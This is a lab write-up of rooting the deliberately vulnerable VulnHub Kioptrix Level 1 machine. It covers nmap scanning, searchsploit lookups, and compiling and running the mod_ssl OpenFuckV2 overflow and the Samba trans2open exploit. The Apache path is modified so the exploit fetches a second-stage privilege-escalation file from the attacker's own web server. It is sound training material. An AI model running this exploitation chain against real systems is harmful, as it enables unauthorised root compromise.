# Kioptrix Level 1 — Exploitation Writeup

**Target:** Kioptrix Level 1 (VulnHub)
**Attacker:** Kali Linux
**Network:** Attacker `192.168.56.130` · Target `192.168.56.131`

Two independent remote exploitation paths were found and exploited on this box: an Apache/OpenSSL buffer overflow and a Samba remote code execution bug. Both led to root.

---

## Phase 1 — Connectivity and Reconnaissance

**Goal:** confirm the target is alive and find open ports.

```bash
ping 192.168.56.131
```
Successful replies confirmed the host was up.

```bash
sudo nmap -T4 -sS -Pn -p1-1024 192.168.56.131
```
Found 5 open ports: `22` (SSH), `80` (HTTP), `111` (RPCBIND), `139` (NetBIOS/SMB), `443` (HTTPS).

```bash
sudo nmap -sC -sV -p 22,80,111,139,443 192.168.56.131
```
Identified **Apache httpd 1.3.20** on 80/443 and **Samba smbd** on 139 — both old enough to have public exploits.

---

## Phase 2 — Vulnerability Identification

```bash
searchsploit Apache 1.3.20
```
→ `Apache mod_ssl < 2.8.7 OpenSSL - 'OpenFuckV2.c' Remote Buffer Overflow` (`unix/remote/47080.c`)

```bash
searchsploit Samba 2.2.1a
```
→ `Samba < 2.2.8 (Linux/BSD) - Remote Code Execution` (`multiple/remote/10.c`)

Both exploits were pulled from the local Exploit-DB mirror rather than relying on Metasploit, to confirm I could identify and weaponize a CVE manually.

---

## Phase 3 — Exploitation: Apache (OpenFuckV2)

```bash
searchsploit -m unix/remote/47080.c
gcc 47080.c -o exploit -lcrypto
```
First compile attempt failed: `openssl/ssl.h: No such file or directory` — Kali had the OpenSSL runtime but not the dev headers.

```bash
sudo apt update && sudo apt install libssl-dev -y
gcc 47080.c -o exploit -lcrypto   # now compiles (deprecation warnings only, harmless)
```

```bash
./exploit 0x6b 192.168.56.131 -c 40
```
`0x6b` is the RedHat offset. The exploit spawned a shell as `apache`, then failed: `Unable to establish SSL connection` — because the exploit tries to download a second-stage privilege-escalation file (`ptrace-kmod.c`) from a dead external URL.

**Fix:** hosted the missing file myself instead of relying on the original link.

```bash
wget https://raw.githubusercontent.com/piyush-saurabh/exploits/master/ptrace-kmod.c
python3 -m http.server 8080
# edited 47080.c to point at http://192.168.56.130:8080/ptrace-kmod.c instead of the dead URL
gcc 47080.c -o exploit -lcrypto
./exploit 0x6b 192.168.56.131 -c 40
```
**Result:** exploit pulled `ptrace-kmod.c` from my local server, escalated privileges, and `whoami` returned `root`.

---

## Phase 4 — Exploitation: Samba (trans2open)

```bash
gcc 10.c -o exploit -lcrypto
```
Failed: `conflicting types for 'usage'`, `conflicting types for 'shell'` — the exploit was written in 2003 against an old K&R-style C standard that modern GCC rejects by default.

```bash
gcc -std=gnu89 10.c -o exploit-smb
./exploit-smb -b 0 192.168.56.131
```
`-std=gnu89` allows the legacy function declarations to compile. `-b 0` brute-forces the Linux offset since it wasn't known in advance.

**Result:** shell spawned, `whoami` returned `root` — a second, independent path to full compromise.

---

## Phase 5 — Post-Exploitation

```bash
whoami
ls
cd /
cd /usr/bin && ls
```
Confirmed root access and did basic filesystem enumeration before exiting cleanly.

---

## Takeaways

- Two unrelated services (Apache, Samba) on the same box were each independently exploitable — a reminder that a single hardened service doesn't mean a hardened host.
- Public exploit code is rarely plug-and-play: compiler strictness and dead external dependencies (the `ptrace-kmod.c` download) both had to be fixed by hand before either exploit worked.
- Hosting the missing second-stage file on a local HTTP server instead of trusting a 20-year-old external link was the key fix for the Apache path.
